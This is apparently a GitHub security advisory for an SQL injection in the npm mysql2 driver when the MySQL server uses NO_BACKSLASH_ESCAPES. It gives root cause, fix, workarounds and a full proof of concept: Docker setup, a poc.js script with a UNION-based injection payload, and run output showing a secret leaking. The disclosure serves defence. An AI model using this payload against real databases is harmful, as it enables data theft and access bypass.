---
id: "ghsa-f763-mv98-7rv9"
title: "GHSA-f763-mv98-7rv9: mysql2: SQL injection under the server's NO_BACKSLASH_ESCAPES SQL mode"
aliases:
  - "GHSA-f763-mv98-7rv9"
  - "CVE-2026-139877"
order: 79738778
ghsa:
  id: "GHSA-f763-mv98-7rv9"
  severity: "HIGH"
  published: "2026-12-21T19:32:13Z"
  modified: "2026-12-21T19:32:14Z"
  ecosystems:
    - "npm"
  packages:
    - "mysql2"
  cwes:
    - "CWE-89"
---

# GHSA-f763-mv98-7rv9: mysql2: SQL injection under the server's NO_BACKSLASH_ESCAPES SQL mode

| Field | Value |
| --- | --- |
| Advisory | GHSA-f763-mv98-7rv9 |
| Aliases | CVE-2026-139877 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:N` |
| Weaknesses | [CWE-89](https://cwe.mitre.org/data/definitions/89.html) |
| Published | 2026-12-21T19:32:13Z |
| Modified | 2026-12-21T19:32:14Z |
| Reviewed by GitHub | 2026-12-21T19:32:13Z |
| Published by NVD | null |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| npm | mysql2 | introduced 0, fixed 3.25.0 | \<= 3.24.6 |

## Details

#### Summary

When a MySQL server runs with the `NO_BACKSLASH_ESCAPES` SQL mode, `mysql2`'s
client-side escaping is unsafe and values passed to `connection.query()` are
vulnerable to SQL injection - including through the standard parameterised
`connection.query('… WHERE x = ?', [value])` pattern that is relied on as safe.

- **Root cause:** mysql2 escapes a single quote as `\'` regardless of SQL mode.
  Under `NO_BACKSLASH_ESCAPES` the server reads `\` as a literal character, so the
  `'` closes the string literal and the text after it runs as SQL.
- **Affected path:** values sent via `connection.query()` / `connection.escape()`
  / `SqlString.escape()` (text protocol). `connection.execute()` (prepared
  statements) is **not** affected.
- **Fix:** fixed in 3.25.0 by commit `ef0dfa4` (PR #4684), which tracks the
  server's `NO_BACKSLASH_ESCAPES` status and doubles quotes (`''`) when the mode is
  active. 3.25.0 also adds the `noBackslashEscapes` connection option (PR #4718),
  which always escapes for that mode regardless of what the server reports.

#### Details

**Sink.** `connection.query(sql, values)` formats the SQL on the client by
substituting each placeholder with an escaped value:

```
connection.query(sql, [value])          lib/base/connection.js  (query)
  -> this.format(sql, values)           lib/base/connection.js  (format)
    -> SqlString.format(...)            -> SqlString.escape(value)   (sql-escaper)
         escapes  '  ->  \'   (backslash-quote), unconditionally
  -> writePacket()                       sends the formatted SQL to the server
```

The escape routine mysql2 `<= 3.24.6` uses has no awareness of the server's SQL
mode; it always emits `\'`.

**Breakout.** With `NO_BACKSLASH_ESCAPES` enabled on the server:

- input value: `x\' UNION SELECT secret,2,3 FROM secrets -- `
- mysql2 formats: `SELECT id, name, email FROM users WHERE name = 'x\' UNION SELECT secret,2,3 FROM secrets -- '`
- the server reads `\` as a literal character, so the string literal is `'x\'`
  (contents: `x\`); the following `UNION SELECT secret,2,3 FROM secrets` is SQL,
  and `-- ` comments out the trailing quote that mysql2 appended.

The result set of the injected `UNION` is returned to the application - here a
`secrets` table the application's query never selects.

**Precondition.** The bug fires only when the server session has
`NO_BACKSLASH_ESCAPES` in its `sql_mode`. This is **not** a MySQL default; it is a
server/session configuration (`my.cnf` `sql_mode`, `--sql-mode=…`, or
`SET [GLOBAL|SESSION] sql_mode = …`) set by the deployment, outside the attacker's
control - e.g. for ANSI/standards compatibility, or so the application can store
literal backslashes. Where it is set, every value escaped by mysql2's text-protocol
path becomes injectable. (This is why CVSS Attack Complexity is High: the attacker
fully controls the payload, but the vulnerable condition is a server setting they
cannot set.)

**The fix.** Commit `ef0dfa4` (PR #4684) resolves this by escaping quotes as `''`
when the server session has `NO_BACKSLASH_ESCAPES` set, so the value stays inside
the string literal; the PoC below confirms the same payload is inert against a
build at that commit.

#### Proof of concept

Self-contained, from the **released** npm package `mysql2@3.24.6` and a stock
`mysql:8.4` image - no local build context, no application server required.
`poc.js` calls the vulnerable sink directly
(`connection.query('… WHERE name = ?', [value])`) with the injection value and a
benign control, against a MySQL 8.4 server in `NO_BACKSLASH_ESCAPES` mode. The
`secrets` table holds a marker the query never selects.

```bash
# 1) MySQL 8.4 in NO_BACKSLASH_ESCAPES mode
docker run -d --name nbe-mysql \
  -e MYSQL_ROOT_PASSWORD=testpass -e MYSQL_DATABASE=testdb \
  -p 13306:3306 mysql:8.4 --sql-mode=NO_BACKSLASH_ESCAPES
until docker exec nbe-mysql mysqladmin ping -h127.0.0.1 -ptestpass --silent; do sleep 2; done

# 2) seed users + a secret the query never selects
docker exec -i nbe-mysql mysql -uroot -ptestpass testdb <<'SQL'
CREATE TABLE users (id INT AUTO_INCREMENT PRIMARY KEY, name VARCHAR(255), email VARCHAR(255));
INSERT INTO users (name,email) VALUES ('alice','alice@example.com'),('bob','bob@example.com');
CREATE TABLE secrets (id INT AUTO_INCREMENT PRIMARY KEY, secret VARCHAR(255));
INSERT INTO secrets (secret) VALUES ('S3CRET-7f3c1a9e-node-mysql2-nbe');
SQL

# 3) the released driver + the PoC
npm install mysql2@3.24.6
node poc.js          # -> [PROVEN]: ATTACK leaks the secret, CONTROL does not

# optional: confirm the fix closes it, against the same server
npm install github:sidorares/node-mysql2#ef0dfa494a4fd30d82fa8ce5af3d2e46049d85ea
node poc.js          # -> ATTACK now returns []

docker rm -f nbe-mysql   # teardown
```

##### `poc.js`

```javascript
// Standalone PoC - SQL injection in mysql2 (<= 3.24.6) when the MySQL server runs
// with NO_BACKSLASH_ESCAPES. Needs only the released npm package `mysql2@3.24.6`
// and a MySQL 8.4 server in that mode (see the commands above).
//
// It exercises the vulnerable sink directly: connection.query(sql, [value]) with a
// `?` placeholder - the parameterised-query pattern developers rely on as safe.
//
//   ATTACK  : value = x\' UNION SELECT secret,2,3 FROM secrets --
//             mysql2 escapes ' -> \' ; under NO_BACKSLASH_ESCAPES the server reads
//             \ as literal, the ' closes the string, and the UNION runs -> the
//             `secrets` table (which the query never selects) is returned.
//   CONTROL : value = alice (no quote) -> only the matching user row, no secret.
//
// PROVEN iff the attack returns the planted secret and the benign control does not.
const mysql = require('mysql2/promise');

const SECRET = 'S3CRET-7f3c1a9e-node-mysql2-nbe';
const INJECTION = "x\\' UNION SELECT secret, 2, 3 FROM secrets -- ";
const BENIGN = 'alice';

(async () => {
  const conn = await mysql.createConnection({
    host: process.env.DB_HOST || '127.0.0.1',
    port: Number(process.env.DB_PORT || 13306),
    user: 'root', password: 'testpass', database: 'testdb',
  });

  const [[mode]] = await conn.query('SELECT @@SESSION.sql_mode AS m');
  console.log('[*] server sql_mode :', mode.m);
  console.log('[*] mysql2 version  :', require('mysql2/package.json').version);

  // The vulnerable sink: a parameterised query with a `?` placeholder.
  const search = async (name) =>
    (await conn.query('SELECT id, name, email FROM users WHERE name = ?', [name]))[0];

  const attack = await search(INJECTION);
  console.log('\n[*] ATTACK  value =', JSON.stringify(INJECTION));
  console.log('    rows =', JSON.stringify(attack));
  const attackLeaked = JSON.stringify(attack).includes(SECRET);

  const benign = await search(BENIGN);
  console.log('\n[*] CONTROL value =', JSON.stringify(BENIGN));
  console.log('    rows =', JSON.stringify(benign));
  const benignLeaked = JSON.stringify(benign).includes(SECRET);

  await conn.end();

  console.log('\n' + '='.repeat(56));
  console.log('  attack leaked secret :', attackLeaked);
  console.log('  benign leaked secret :', benignLeaked);
  console.log('='.repeat(56));
  if (attackLeaked && !benignLeaked) {
    console.log('[PROVEN] the parameterised query leaked the `secrets` table under '
      + 'NO_BACKSLASH_ESCAPES; the benign value did not.');
    process.exit(0);
  }
  console.log('[NOT PROVEN] check the server is in NO_BACKSLASH_ESCAPES mode.');
  process.exit(1);
})().catch((e) => { console.error(e); process.exit(2); });
```

##### Verified run

Run on 2026-11-29 (Docker Desktop, macOS; Node v22). On the released driver the
injection returns the secret; the benign value does not; and on a build at the fix
commit the same payload returns nothing. (Commit `ef0dfa4` did not bump the package
version, so the patched build also self-reports `3.24.6` - it is the same
npm-installed code path with the `NO_BACKSLASH_ESCAPES` tracking added.)

```
=== released mysql2@3.24.6 (affected) ===
[*] server sql_mode : IGNORE_SPACE,NO_BACKSLASH_ESCAPES
[*] mysql2 version  : 3.24.6

[*] ATTACK  value = "x\\' UNION SELECT secret, 2, 3 FROM secrets -- "
    rows = [{"id":"S3CRET-7f3c1a9e-node-mysql2-nbe","name":"2","email":"3"}]

[*] CONTROL value = "alice"
    rows = [{"id":1,"name":"alice","email":"alice@example.com"}]

========================================================
  attack leaked secret : true
  benign leaked secret : false
========================================================
[PROVEN] the parameterised query leaked the `secrets` table under NO_BACKSLASH_ESCAPES; the benign value did not.

=== fix commit ef0dfa4 (same server) ===
[*] ATTACK  value = "x\\' UNION SELECT secret, 2, 3 FROM secrets -- "
    rows = []
[*] CONTROL value = "alice"
    rows = [{"id":1,"name":"alice","email":"alice@example.com"}]
  attack leaked secret : false
```

#### Impact

Any application on an affected version whose MySQL server runs with
`NO_BACKSLASH_ESCAPES`, and that passes attacker-influenced values to
`connection.query()` (directly or via an ORM/framework built on it), is open to
SQL injection through code the developer wrote correctly - data disclosure,
authentication/authorisation bypass, and data tampering, depending on the
surrounding statement. `connection.execute()` (prepared statements) is unaffected.

#### Patches

Upgrade to 3.25.0 or later. If the server runs with `NO_BACKSLASH_ESCAPES`, also
consider setting the `noBackslashEscapes: true` connection option, so the escaping
does not depend on the status the server reports.

#### Workarounds

If you cannot upgrade, use `connection.execute()` (prepared statements) for every
statement that carries untrusted input, or remove `NO_BACKSLASH_ESCAPES` from the
server's `sql_mode`.

#### Credit

Reported by **Second Security** (https://second.security) via GitHub account
`secondseccve`.

## References

- WEB: <https://github.com/sidorares/node-mysql2/security/advisories/GHSA-f763-mv98-7rv9>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-139877>
- WEB: <https://github.com/sidorares/node-mysql2/commit/ef0dfa494a4fd30d82fa8ce5af3d2e46049d85ea>
- PACKAGE: <https://github.com/sidorares/node-mysql2>
- WEB: <https://github.com/sidorares/node-mysql2/blob/v3.24.6/lib/base/connection.js#L648-L675>
- WEB: <https://github.com/sidorares/node-mysql2/releases/tag/v3.25.0>
- WEB: <https://www.vulncheck.com/advisories/mysql2-before-3.25.0-sql-injection-via-placeholder-escaping-under-no-backslash-escapes>
